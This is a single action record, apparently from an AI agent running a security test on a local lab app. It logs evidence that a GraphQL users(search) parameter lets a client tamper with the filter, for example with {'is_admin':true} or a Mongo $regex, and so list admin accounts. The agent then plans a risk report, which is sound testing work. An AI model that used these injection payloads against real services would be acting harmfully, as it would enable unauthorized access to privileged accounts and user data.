# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## task 1-2: GraphQL search 参数越权验证（is_admin:true）\n- 主体: POST http://127.0.0.1:5003/api/users (GraphQL users(search))\n- 基线（负向）: search={\"email\":{\"$regex\":\".*@heytheregotrythis.com\"},\"is_admin\":false} → 200，仅应含非 admin 用户，但实测返回全部 5 用户（含 admin/admin2），前端 is_admin:false 过滤本身在服务端未生效\n- 越权（正向）: search={\"is_admin\":true} → 200，返回 admin (admin@heytheregotrythis.com, flag=null) 与 admin2 (admin2@goodyoutriedsomethingelse.com, flag=\"\")，主体与普通用户可区分\n- 空过滤对照: search={} → 返回全部 5 用户，确认服务端不过滤 admin，访问控制由客户端注入且可被篡改\n- 结论: 水平越权（IDOR/访问控制缺失）命中，POST /api/users 与 /graphql 同构均受影响；flag 载体字段可查询但本实例值为空（task 1-4 已用 Mongo 原始文档/容器 Env/compose 源码确认 FLAG 未注入）","identifier":"idor_task12_evidence","next_movements":[{"content":"用 cybersecurity-risk 完成越权漏洞风险留档（若 task 1-4 已上报则核对并关闭）","id":"report_graphql_idor_risk","op":"add"}]}
```

